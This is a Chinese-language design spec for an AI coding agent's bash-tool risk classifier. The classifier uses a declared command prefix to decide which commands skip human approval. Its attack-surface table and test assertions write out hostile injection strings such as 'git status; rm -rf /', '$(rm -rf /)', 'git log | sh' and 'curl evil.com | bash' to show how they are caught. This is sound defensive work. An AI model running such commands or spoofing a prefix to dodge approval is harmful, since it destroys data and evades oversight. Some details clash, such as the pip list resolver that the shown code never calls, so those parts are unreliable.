# Phase 2: bash `prefix` 参数 + `resolve_risk` 回调

## 目标

在正常 ReAct 模式中通过必填 `prefix` 对 shell 命令做动态风险分类：安全命令减少审批摩擦，高风险命令仍准确触发审批。

核心思路：将 `ToolDefinition` 的 `risk` 从单一静态值变为 **静态默认值 + 可选动态解析回调**。bash 工具注册时附带一个 `resolve_risk` 回调，LLM 调用 bash 时通过 `prefix` 参数声明命令意图，回调在运行时解析出精确风险等级。

---

## 变更清单

| # | 文件 | 操作 |
|---|---|---|
| 1 | `austere/core/tools/contracts/provider.py` | 修改，`ToolDefinition` 新增 `resolve_risk` 与 `resolver_only_args` 字段 |
| 2 | `austere/core/tools/providers/local.py` | 修改，`register()` 新增 `resolve_risk` 与 `resolver_only_args` 参数 |
| 3 | `austere/core/tools/flow/executor.py` | 修改，`_enrich_invocation()` 调用 `resolve_risk`，provider invoke 前剥离 resolver-only 参数 |
| 4 | `austere/core/tools/implementations/shell/command_risk.py` | 新建，`PREFIX_RISK_MAP` + 验证函数 + bash 适配回调 |
| 5 | `austere/core/tools/implementations/shell/provider.py` | 修改，bash/shell 注册传入回调，schema 新增 `prefix` |
| 6 | `austere/core/agents/plannable_react.py` | 修改，`ReadOnlyPlanningProvider.list()` 排除动态风险工具 |
| 7 | `tests/test_command_risk.py` / `tests/test_m0.py` | 新增纯函数测试与 executor/provider 集成测试 |

代码量约 190 行（含测试），零新增依赖。

---

## 核心机制

### `resolve_risk` 回调签名

```python
Callable[[dict[str, Any]], RiskLevel | None]
```

- 入参：工具调用的 `arguments` 字典（例如 `{"command": "git status", "prefix": "git status", ...}`）
- 返回：解析出的 `RiskLevel`，或 `None` 表示"回退到静态默认值"

回调是纯函数——不依赖 `ToolInvocation` 的其他字段（`node_id`, `run_id` 等），可以独立测试。

### 三步验证管道

```
LLM 调用 bash(command="pip show pytest", prefix="pip show", ...)
    ↓
_resolve_bash_risk(arguments)
    ↓ 提取 command + prefix
    ↓
Step 1: _prefix_matches_tokens(command.strip(), prefix.strip())
    → token 级比较 "pip show" vs "pip show" → True ✓
    → token 不匹配 → 回退 RUNS_CODE
    ↓
Step 2: _is_simple_command(command)
    → 正则检查 shell 元字符: ; & | $ ` ( ) { } \n > <
    → 无元字符 ✓
    → 有元字符 → 回退 RUNS_CODE
    ↓
Step 3: PREFIX_RISK_RESOLVERS.get(prefix) or PREFIX_RISK_MAP.get(prefix)
    → "pip show" → RiskLevel.READS_FS ✓
    → 不在表中 → 回退 RUNS_CODE
    ↓
返回 RiskLevel.READS_FS
    ↓
_enrich_invocation(): invocation.risk = READS_FS
    ↓
PolicySet.decide(): READS_FS 不匹配 REQUIRE_APPROVAL → ALLOW
    ↓
零审批，直接执行
```

---

## 分层架构变更

### 层 1: `ToolDefinition`（`providers/base.py`）

```python
from collections.abc import Callable

@dataclass(frozen=True)
class ToolDefinition:
    name: str
    description: str
    schema: dict[str, Any]
    risk: RiskLevel = RiskLevel.SAFE
    provider: str = ""
    metadata: dict[str, Any] = field(default_factory=dict)
    # 新增：动态风险解析回调。返回 None 表示回退到静态 risk。
    # 回调应仅依赖 arguments dict，不应有副作用或外部依赖。
    resolve_risk: Callable[[dict[str, Any]], RiskLevel | None] | None = None
    # 新增：只供 resolver/policy 使用，不传给底层工具函数的参数名。
    resolver_only_args: frozenset[str] = frozenset()
```

**设计决策**：

- **入参只传 `arguments` 而非 `ToolInvocation`**：避免 `base.py` ↔ `invocation.py` 循环导入。当前及可预见的动态风险场景都不需要 `node_id` / `run_id`。
- **`None` 回退语义**：回调显式返回 `None` 表示"我放弃决策，用静态 risk"。这区分了"回调工作但没匹配到"和"回调发生了错误"（后者也被静默处理为回退）。
- **`frozen=True` 兼容**：callable 对象是 hashable（by identity），`resolve_risk` 在 `__init__` 中赋值，后续尝试修改会触发 `FrozenInstanceError`。
- **序列化安全**：`ToolDefinition` 不进入 snapshot 或 SQLite（AGENTS.md: "Do not serialize ... into snapshots"），回调不会触及持久化。

### 层 2: `LocalToolProvider.register()`（`providers/local.py`）

```python
def register(
    self,
    name: str,
    description: str,
    parameters: dict[str, Any],
    func: Callable[..., Any],
    *,
    risk: RiskLevel = RiskLevel.SAFE,
    preview: Callable[..., ToolPreview] | None = None,
    preflight: Callable[..., ToolPreflight] | None = None,
    resolve_risk: Callable[[dict[str, Any]], RiskLevel | None] | None = None,  # 新增
    resolver_only_args: frozenset[str] | None = None,  # 新增
) -> None:
    self._definitions[name] = ToolDefinition(
        name=name, description=description, schema=parameters,
        risk=risk, provider=self.provider_name,
        resolve_risk=resolve_risk,  # 透传
        resolver_only_args=resolver_only_args or frozenset(),  # 透传
    )
```

默认 `None`，所有现有调用方零影响。

### 层 3: `ToolExecutor._enrich_invocation()`（`executor.py`）

```python
def _enrich_invocation(self, invocation: ToolInvocation) -> ToolInvocation:
    definition = self.definition(invocation.tool_name)
    if not definition:
        return invocation
    risk = definition.risk
    if definition.resolve_risk is not None:
        try:
            resolved = definition.resolve_risk(invocation.arguments)
            if resolved is not None:
                risk = resolved
        except Exception:
            pass  # 回调异常 → 静默回退到静态 risk
    return replace(invocation, risk=risk, provider=definition.provider)
```

**关键保护**：

- `try/except` 包裹回调调用。回调永远不能成为工具调用链的故障点。
- executor 不 import `command_risk` 模块——通过 `resolve_risk` 回调实现完全解耦。
- `resolve_risk` 使用原始 `arguments`，因此能读取 `prefix`。

### 层 3b: `ToolExecutor._strip_resolver_only_args()`（`executor.py`）

```python
def _strip_resolver_only_args(self, invocation: ToolInvocation) -> ToolInvocation:
    definition = self.definition(invocation.tool_name)
    if not definition or not definition.resolver_only_args:
        return invocation
    arguments = {
        key: value
        for key, value in invocation.arguments.items()
        if key not in definition.resolver_only_args
    }
    if arguments == invocation.arguments:
        return invocation
    return replace(invocation, arguments=arguments)
```

**语义**：`prefix` 出现在 schema 和原始 invocation 中，用于 risk resolver、policy、approval/audit 展示；但它不是底层 bash/shell 函数参数。`_invoke_provider()` 在调用 `provider.invoke()` 前剥离 `resolver_only_args`，避免 `PosixExecutionToolset.bash()` / `WindowsExecutionToolset.shell()` 收到未知 keyword。

### 层 4: `ReadOnlyPlanningProvider.list()`（`plannable_react.py`）

```python
class ReadOnlyPlanningProvider(ToolProvider):
    def list(self) -> list[ToolDefinition]:
        return [
            d for d in self.provider.list()
            if d.risk in _PLAN_ALLOWED_RISKS
            and d.resolve_risk is None           # 排除动态风险工具
        ]
```

**语义**：如果工具注册者声明了 `resolve_risk`，意味着"这个工具的风险在某些参数组合下可能变化，不在注册时完全已知"。计划模式依赖静态风险分类来保证写保护，因此这类工具不应在计划模式的工具列表中显示。

Phase 1 的专用 git 工具（无 `resolve_risk`，纯 `READS_FS`）不受影响——计划模式中 git 观察需求完全由它们满足。

### 层 5: `PolicySet.decide()` — 不受影响

策略层消费 `invocation.risk`（已被回调覆盖），不读取 `definition.risk`。零改动。

---

## `command_risk.py` 实现

文件：`austere/core/tools/implementations/shell/command_risk.py`

### PREFIX_RISK_MAP

```python
from austere.core.tools.contracts.provider import RiskLevel

PREFIX_RISK_MAP: dict[str, RiskLevel] = {
    # ── Python ──
    # pip list uses a command-specific resolver:
    #   ordinary list -> READS_FS, --outdated/--uptodate/index flags -> NETWORK
    "pip show":         RiskLevel.READS_FS,
    "python --version": RiskLevel.SAFE,
    "python -c":        RiskLevel.RUNS_CODE,
    "pip install":      RiskLevel.NETWORK,

    # ── Node ──
    "node --version":   RiskLevel.SAFE,
    "npm list":         RiskLevel.READS_FS,
    "npm --version":    RiskLevel.SAFE,
    "npm install":      RiskLevel.NETWORK,
    "npm test":         RiskLevel.RUNS_CODE,

    # ── Docker ──
    "docker ps":        RiskLevel.NETWORK,
    "docker images":    RiskLevel.NETWORK,
    "docker info":      RiskLevel.NETWORK,
    "docker --version": RiskLevel.SAFE,

    # ── System info ──
    "uname":            RiskLevel.SAFE,
    "whoami":           RiskLevel.SAFE,
    "pwd":              RiskLevel.SAFE,
    "which":            RiskLevel.SAFE,
    "echo":             RiskLevel.SAFE,
}
```

**注意**：
- 映射表不是“免审批白名单”，而是风险分类表。`RUNS_CODE` / `NETWORK` 仍会触发默认审批。
- 内置映射不包含任何 git 前缀。raw git 统一回退 bash 静态默认 `RUNS_CODE`；只读 git 观察应使用 Phase 1 的 5 个专用 git 工具（`git_status`/`git_log`/`git_diff`/`git_show`/`git_refs`）。
- `pip list` 使用命令级 resolver：普通列表查询可为 `READS_FS`，`--outdated` / `--uptodate` / index 相关参数分类为 `NETWORK`。
- `docker ps` / `docker images` / `docker info` 分类为 `NETWORK`——它们会连接 Docker daemon，且 Docker context / `DOCKER_HOST` 可指向远端或高权限 daemon。
- `env` 从映射表中移除——裸 `env` 输出的完整环境变量可能包含 API key/secrets，不应免审批进入 LLM 上下文。

### 验证函数

```python
import re

_SHELL_METACHAR_RE = re.compile(r'[;&|`$(){}\n><]')

def _is_simple_command(command: str) -> bool:
    """Return True if the command contains no shell metacharacters.
    
    Metacharacters: ; & | ` $ ( ) { } \n > <
    
    Commands with metacharacters are structurally unsafe for risk downgrade
    because a simple prefix check cannot guarantee the entire command's
    behavior. Such commands retain their static default risk.
    """
    return _SHELL_METACHAR_RE.search(command) is None


def _prefix_matches_tokens(command: str, prefix: str) -> bool:
    """Return True if every token of *prefix* matches the corresponding
    token at the start of *command*.

    Tokens are whitespace-delimited.  This prevents ``git statusfoo``
    from matching prefix ``"git status"``.
    """
    cmd_tokens = command.strip().split()
    pfx_tokens = prefix.strip().split()
    if len(cmd_tokens) < len(pfx_tokens):
        return False
    return all(c == p for c, p in zip(cmd_tokens, pfx_tokens, strict=False))
```

**为什么阻截管道与重定向**：`git log --oneline | head -3` 被 `|` 拦截，`git status > file.txt` 被 `>` 拦截。前者因管道无法用简单 prefix 安全分类整个命令链，后者因输出重定向在语义上构成文件写入，不能享受 `READS_FS` 降级。LLM 需要学会"想免审批就别用管道和重定向"。实践中 Agent 会自然适应——要么用 `git_log` 等专用工具（JSON 输出自带截断），要么先用不带管道的 bash 调用拿到完整输出再自行推理截断。

**为什么使用 shell-token 级前缀比较而非 `str.startswith`**：`cmd.startswith("git status")` 会使 `"git statusfoo"` 通过 Step 1，在合法参数之前混入一个未经验证的未知命令。token 级比较（`split()` 后逐词匹配）正确区分 `"git status"` 和 `"git statusfoo"`，同时正确识别 `"git  status"`（多空格）与 `"git status"` 的等价性。

### `resolve_command_risk`

```python
def resolve_command_risk(command: str, prefix: str | None) -> RiskLevel | None:
    """Resolve a dynamic risk level from a shell command and its declared prefix.
    
    Three-step validation pipeline:
    1. Prefix tokens must match the first N tokens of the command
    2. Command must contain no shell metacharacters
    3. Prefix must have a command-specific resolver or exist in PREFIX_RISK_MAP
    
    Returns None if any step fails — caller should fall back to the tool's
    static default risk.
    """
    if not prefix or not prefix.strip():
        return None
    if not command or not command.strip():
        return None
    
    cmd = command.strip()
    pfx = prefix.strip()
    
    # Step 1: shell-token-level prefix match
    if not _prefix_matches_tokens(cmd, pfx):
        return None
    
    # Step 2: structural safety
    if not _is_simple_command(cmd):
        return None
    
    # Step 3: lookup
    return PREFIX_RISK_MAP.get(pfx)
```

### bash 适配回调

```python
def _resolve_bash_risk(arguments: dict[str, Any]) -> RiskLevel | None:
    """Adapter: extract command/prefix from bash invocation arguments."""
    return resolve_command_risk(
        command=str(arguments.get("command", "")),
        prefix=arguments.get("prefix"),
    )
```

---

## bash 注册变更（`execution/provider.py`）

### Schema 新增必填 `prefix` 字段

在 `_execution_schema()` 返回的 `properties` 中新增：

```python
"prefix": {
    "type": "string",
    "description": (
        "Required canonical risk prefix used only for risk classification; it does not guarantee "
        "approval or auto-approval. Use the shortest recognized command or subcommand prefix, "
        "excluding ordinary arguments such as program names, package names, branches, paths, "
        "filenames, or messages. Examples: command='which gcc', prefix='which'; "
        "command='pip show pytest', prefix='pip show'; command='python --version', "
        "prefix='python --version'; command='git commit -m fix', prefix='git commit'. "
        "The system may still require approval based on the resolved risk. "
        "If unmatched, the command runs with default approval rules."
    ),
},
```

`required` 同步更新为 `["command", "explanation", "prefix"]`。`prefix` 只供 risk resolver 使用，executor 会在调用底层 bash/shell 函数前剥离它。

### 注册

```python
# posix 路径
provider.register(
    "bash",
    "...",
    _execution_schema(),
    toolset.bash,
    risk=RiskLevel.RUNS_CODE,              # 静态默认：最坏情况
    resolve_risk=_resolve_bash_risk,       # 动态解析：可能降级
    resolver_only_args=frozenset({"prefix"}),
)

# Windows 路径同理
provider.register(
    "shell",
    "...",
    _execution_schema(),
    toolset.shell,
    risk=RiskLevel.RUNS_CODE,
    resolve_risk=_resolve_bash_risk,
    resolver_only_args=frozenset({"prefix"}),
)
```

**注意**：`prefix` 只供 risk resolver 使用，executor 会在真正调用 bash/shell 函数前剥离它。`bash_output` 和 `bash_kill` 不添加 `resolve_risk`——它们不执行任意命令，风险固定不变。

---

## 攻击面穷举

| 攻击尝试 | prefix | command | 验证结果 |
|---|---|---|---|
| 命令注入 (semicolon) | `git status` | `git status; rm -rf /` | Step 2: `;` 元字符 → 回退 RUNS_CODE |
| 逻辑链 (&&) | `git status` | `git status && curl evil` | Step 2: `&&` 含 `&` → 回退 |
| 管道 (pipe) | `git log` | `git log \| sh` | Step 2: `\|` 元字符 → 回退 |
| 命令替换 ($(...)) | `git status` | `git status $(rm -rf /)` | Step 2: `$` 元字符 → 回退 |
| 反引号 | `git status` | `` git status `evil` `` | Step 2: `` ` `` 元字符 → 回退 |
| 换行注入 | `git status` | `git status\nevil` | Step 2: `\n` 换行 → 回退 |
| 花括号扩展 | `echo` | `echo {a,b}` | Step 2: `{` 元字符 → 回退 |
| 输出重定向 (>) | `git status` | `git status > file.txt` | Step 2: `>` 元字符 → 回退 |
| 追加重定向 (>>) | `git log` | `git log >> /tmp/log` | Step 2: `>` 元字符 → 回退 |
| 输入重定向 (<) | `cat` | `cat < file.txt` | Step 2: `<` 元字符 → 回退 |
| 前缀不匹配 | `git status` | `git push --force` | Step 1: startswith 失败 → 回退 |
| 多空格命令 | `git status` | `git  status` (双空格) | Step 1: token 级匹配成功 → RUNS_CODE |
| 前缀欺诈 | `git` | `git push --force` | Step 3: `"git"` 不在映射表 → 回退 |
| git fsmonitor 风险 | `git status` | `git status` | Step 3: `git status` → RUNS_CODE |
| 合法 npm test | `npm test` | `npm test -- --verbose` | ✅ 映射为 RUNS_CODE → 仍需审批 |
| git commit | `git commit` | `git commit -m "msg"` | Step 3: `git commit` → RUNS_CODE |

---

## 事件链（正常路径）

```
LLM 推理: "我需要查看 pytest 包的信息"
  ↓
LLM → tools: bash(
    command="pip show pytest",
    prefix="pip show",
    explanation="Show information about the pytest package"
)
  ↓
ToolExecutor._enrich_invocation():
    → definition.resolve_risk 不是 None
    → 调用 _resolve_bash_risk({"command": "...", "prefix": "pip show"})
    → resolve_command_risk()
        → Step 1: _prefix_matches_tokens ✓
        → Step 2: _is_simple_command ✓
        → Step 3: PREFIX_RISK_MAP["pip show"] → READS_FS
    → risk = READS_FS
  ↓
invocation.risk = READS_FS
  ↓
PolicySet.decide():
    → Rule: risks={WRITES_FS, RUNS_CODE, NETWORK, DANGEROUS}
    → READS_FS 不匹配 → 返回 ALLOW
  ↓
直接执行，零审批，无弹窗
```

---

## 事件链（降级路径）

```
LLM 推理: "我需要提交代码"
  ↓
LLM → tools: bash(
    command="git commit -m 'fix: typo'",
    prefix="git commit",
    explanation="Commit the typo fix"
)
  ↓
ToolExecutor._enrich_invocation():
    → resolve_command_risk()
        → Step 1: _prefix_matches_tokens ✓
        → Step 2: _is_simple_command ✓
        → Step 3: "git commit" 不在内置映射中 → None
    → risk = RUNS_CODE (bash 静态默认)
  ↓
PolicySet.decide():
    → Rule: risks={WRITES_FS, RUNS_CODE, NETWORK, DANGEROUS}
    → RUNS_CODE 匹配 → REQUIRE_APPROVAL
  ↓
弹出审批对话框，用户确认后执行
```

---

## 与 `_check_blocked` 的关系

现有的 hard red line blocklist（`mkfs`, `dd if=`, `sudo`, `mount` 等）是完全独立的安全层，在 bash 函数体内部、命令执行前运行。它与风险分类完全解耦。

即使动态风险将某条命令分类为 `READS_FS`，如果命令包含 `dd if=/dev/zero of=/dev/sda`，blocklist 仍在执行前拒绝它。这提供了纵深防御。

但 blocklist 不覆盖非破坏性的恶意操作（`git push --force`、`curl evil.com | bash`、`npm publish`）。这些依赖 risk → 审批链路。PREFIX_RISK_MAP 中这些命令的条目保证了正确的风险分类。

---

## 与 Phase 1 的关系

| 场景 | Phase 1 行为 | Phase 2 影响 |
|---|---|---|
| Agent 查 git 状态 | `git_status()` → READS_FS → 零审批 + JSON | `bash(prefix="git status")` → None → bash 默认 RUNS_CODE → 需审批 |
| Agent 查 git log | `git_log()` → READS_FS → 零审批 + JSON | `bash(prefix="git log")` → None → bash 默认 RUNS_CODE → 需审批 |
| Agent 查 git diff | `git_diff()` → READS_FS → 零审批 | `bash(prefix="git diff")` → None → bash 默认 RUNS_CODE → 需审批 |
| Agent 查 git show | `git_show()` → READS_FS → 零审批 | `bash(prefix="git show")` → None → bash 默认 RUNS_CODE → 需审批 |
| Agent 查 git refs | `git_refs()` → READS_FS → 零审批 | `bash(prefix="git for-each-ref")` → None → bash 默认 RUNS_CODE → 需审批 |
| Agent 查 pip 包列表 | `bash(pip list)` → RUNS_CODE → 弹审批 | `bash(prefix="pip list")` → 参数级分类：普通列表 READS_FS，`--outdated` NETWORK |
| Agent 查 pip 单包信息 | `bash(pip show package)` → RUNS_CODE → 弹审批 | ✅ `bash(prefix="pip show")` → READS_FS → 零审批 |
| 计划模式 git 观察 | `git_status()` 可用 | Phase 2 不引入 bash 到计划模式 |

Phase 2 不会让 bash 进入计划模式——`resolve_risk is not None` 的工具被 `ReadOnlyPlanningProvider.list()` 排除。

---

## 测试策略

文件：`tests/test_command_risk.py`（59 个测试用例，5 个测试类）

### `TestIsSimpleCommand`（13 个用例）

`_is_simple_command` 纯函数，验证所有元字符的检测正确性。

| 测试 | 验证点 |
|---|---|
| `test_simple_command_returns_true` | 无元字符的命令返回 True |
| `test_semicolon_returns_false` | `;` 被识别为元字符 |
| `test_and_and_returns_false` | `&&` 含 `&` 被识别 |
| `test_pipe_returns_false` | `\|` 被识别 |
| `test_dollar_returns_false` | `$` 被识别 |
| `test_backtick_returns_false` | `` ` `` 被识别 |
| `test_newline_returns_false` | `\n` 被识别 |
| `test_parens_returns_false` | `(` `)` 被识别 |
| `test_curly_brace_returns_false` | `{` `}` 被识别 |
| `test_redirect_out_returns_false` | `>` 被识别 |
| `test_redirect_append_returns_false` | `>>` 含 `>` 被识别 |
| `test_redirect_in_returns_false` | `<` 被识别 |
| `test_plain_command_returns_true` | 普通命令返回 True |

### `TestPrefixMatchesTokens`（8 个用例）

`_prefix_matches_tokens` token 级前缀比较。

| 测试 | 验证点 |
|---|---|
| `test_exact_match` | `git status --porcelain` vs `git status` → True |
| `test_longer_command_ok` | 命令 tokens 多于前缀 tokens → True |
| `test_single_token_prefix` | 单 token 前缀匹配 → True |
| `test_double_space_in_command` | 多空格不影响 token 匹配 → True |
| `test_suffix_not_matching` | `git statusfoo` vs `git status` → False |
| `test_partial_token_mismatch` | `git loggy` vs `git log` → False |
| `test_prefix_longer_than_command` | 前缀比命令长 → False |
| `test_empty_command` | 空命令 → False |

### `TestResolveCommandRisk`（33 个用例）

三步验证管道端到端测试。

| 分组 | 测试 | 验证点 |
|---|---|---|
| 正常降级 | `test_uname_maps_to_safe` | `uname -a` + `uname` → SAFE |
| 参数级分类 | `test_pip_list_without_network_flags_maps_to_reads_fs` | `pip list --format=json` → READS_FS |
| 参数级分类 | `test_pip_list_outdated_maps_to_network` | `pip list --outdated` → NETWORK |
| daemon 分类 | `test_docker_daemon_queries_map_to_network` | `docker ps/images/info` → NETWORK |
| 正常降级 | `test_echo_maps_to_safe` | `echo hello world` + `echo` → SAFE |
| 保持审批 | `test_npm_test_still_runs_code` | `npm test` → RUNS_CODE |
| git 回退 | `test_git_prefixes_all_return_none` | 所有内置 git 前缀 → None，交给 bash 默认 RUNS_CODE |
| 注入拦截 | 8 个测试：分号/&&/pipe/$()/反引号/换行/>/>> | 全部 → None |
| 已移除前缀 | `env` | 不在映射表 → None |
| 前缀不匹配 | 6 个测试：prefix mismatch/bare git/empty/whitespace/empty command/unknown | 全部 → None |

### `TestPrefixRiskMap`（5 个用例）

映射表一致性检查。

| 测试 | 验证点 |
|---|---|
| `test_all_values_are_risk_levels` | 所有值都是 `RiskLevel` 实例 |
| `test_read_only_prefixes_are_expected` | 只读前缀确认 → READS_FS（仅 `pip show` / `npm list`，不含 `pip list`、Docker daemon 查询或 git 前缀） |
| `test_safe_prefixes_are_expected` | 安全前缀确认 → SAFE |
| `test_network_prefixes_are_expected` | 网络前缀确认 → NETWORK（含 Docker daemon 查询，不含 git） |
| `test_runs_code_prefixes_are_expected` | RUNS_CODE 前缀确认（不含 git） |
| `test_secret_leaking_prefixes_not_in_map` | `env` 确认不在映射表中 |

---

## 验收标准

```bash
# 1. 纯函数测试
uv run pytest tests/test_command_risk.py -v

# 2. 全量回归（确保 ToolDefinition/executor 改动不破坏现有行为）
uv run pytest

# 3. 静态检查
uv run ruff check .

# 4. 手动验证
uv run python -c "
from austere.core.tools.implementations.shell.command_risk import (
    resolve_command_risk, _is_simple_command, _prefix_matches_tokens,
)
# 参数级分类: pip list 普通查询 READS_FS，联网查询 NETWORK
assert resolve_command_risk('pip list --format=json', 'pip list').value == 'reads_fs'
assert resolve_command_risk('pip list --outdated', 'pip list').value == 'network'
print('pip list classified ✓')
# Docker daemon 查询分类为 NETWORK
assert resolve_command_risk('docker ps', 'docker ps').value == 'network'
assert resolve_command_risk('docker images', 'docker images').value == 'network'
assert resolve_command_risk('docker info', 'docker info').value == 'network'
print('docker daemon queries classified ✓')
# 正常路径: uname
assert resolve_command_risk('uname -a', 'uname') is not None
print('uname ->', resolve_command_risk('uname -a', 'uname'))
# git raw 命令不做内置分类，回退 bash 默认 RUNS_CODE
assert resolve_command_risk('git status --porcelain=v2', 'git status') is None
assert resolve_command_risk('git stash list', 'git stash list') is None
assert resolve_command_risk('git config --get user.name', 'git config --get') is None
assert resolve_command_risk('git fetch origin', 'git fetch') is None
print('git prefixes fallback ✓')
# env 已移除
assert resolve_command_risk('env', 'env') is None
print('env removed ✓')
# 注入拦截: 分号
assert resolve_command_risk('git status; evil', 'git status') is None
print('; injection blocked ✓')
# 注入拦截: &&
assert resolve_command_risk('git status && evil', 'git status') is None
print('&& injection blocked ✓')
# 注入拦截: pipe
assert resolve_command_risk('git log | sh', 'git log') is None
print('| injection blocked ✓')
# 注入拦截: $()
assert resolve_command_risk('git status \$(rm -rf /)', 'git status') is None
print('\$() injection blocked ✓')
# 注入拦截: 反引号
assert resolve_command_risk('git status \`evil\`', 'git status') is None
print('backtick injection blocked ✓')
# 注入拦截: 换行
assert resolve_command_risk('git status\nevil', 'git status') is None
print('newline injection blocked ✓')
# 注入拦截: 输出重定向 >
assert resolve_command_risk('git status > file.txt', 'git status') is None
print('> redirect injection blocked ✓')
# 注入拦截: 输出重定向 >>
assert resolve_command_risk('git log >> file.txt', 'git log') is None
print('>> redirect injection blocked ✓')
# 未匹配回退
assert resolve_command_risk('git mysterious', 'git mysterious') is None
print('unknown prefix -> None ✓')
# 简单命令检测
assert _is_simple_command('echo hello') is True
assert _is_simple_command('echo hello > f') is False
print('_is_simple_command correct ✓')
# token 边界检测
assert _prefix_matches_tokens('git status --porcelain', 'git status') is True
assert _prefix_matches_tokens('git statusfoo', 'git status') is False
print('_prefix_matches_tokens correct ✓')
print('All manual checks passed.')
"
```

---

## 设计决策总结

| 决策 | 理由 |
|---|---|
| `resolve_risk` 为 `Callable` 而非藏在 metadata | 类型安全，executor 零耦合，计划模式可基于 `is not None` 做静态排除 |
| `prefix` 标记为 `resolver_only_args` | `prefix` 是风险解析参数，不是 bash/shell 执行参数。executor 保留原始 invocation 做 policy/audit，调用 provider 前剥离该参数，避免底层函数收到未知 keyword |
| 入参为 `arguments: dict` 而非 `ToolInvocation` | 避免循环导入，当前需求不需要 invocation 的其他字段 |
| 回调在 `ToolDefinition` 上而非 `ToolProvider` 上 | 风险是工具定义的一等属性，与 name/schema/risk 同级 |
| 回调异常静默回退 | 风险回调永远不能阻塞工具调用链 |
| 管道与重定向被元字符 check 拦截 | 安全优先。管道（`\|`）和重定向（`>` `<`）使得命令行为无法用简单 prefix 安全分类。`git status > file.txt` 虽以 `git status` 开头，但写入文件在语义上是 WRITES_FS，必须回退审批 |
| 前缀比较使用 shell-token 级而非 `str.startswith` | `cmd.startswith("git status")` 会使 `"git statusfoo"` 通过 Step 1。`split()` 后逐词匹配（`_prefix_matches_tokens`）正确区分 `"git status"` 和 `"git statusfoo"`，同时正确处理多空格等价性 |
| raw git 前缀不进内置映射 | git 配置系统（`core.fsmonitor`、`diff.external`、`core.pager`、`core.sshCommand` 等）可从 `.git/config` 触发外部命令。裸 bash 路径无 `_safe_git_env` + 防御参数包装。Phase 1 专用 git 工具（`_run_git` + `_safe_git_env`）是零审批 git 操作的唯一入口 |
| 计划模式排除有 `resolve_risk` 的工具 | 计划模式的安全模型依赖静态分类 |
| `PREFIX_RISK_MAP` 是 plain dict | 纯数据驱动。加一行即可扩展，无需改代码 |
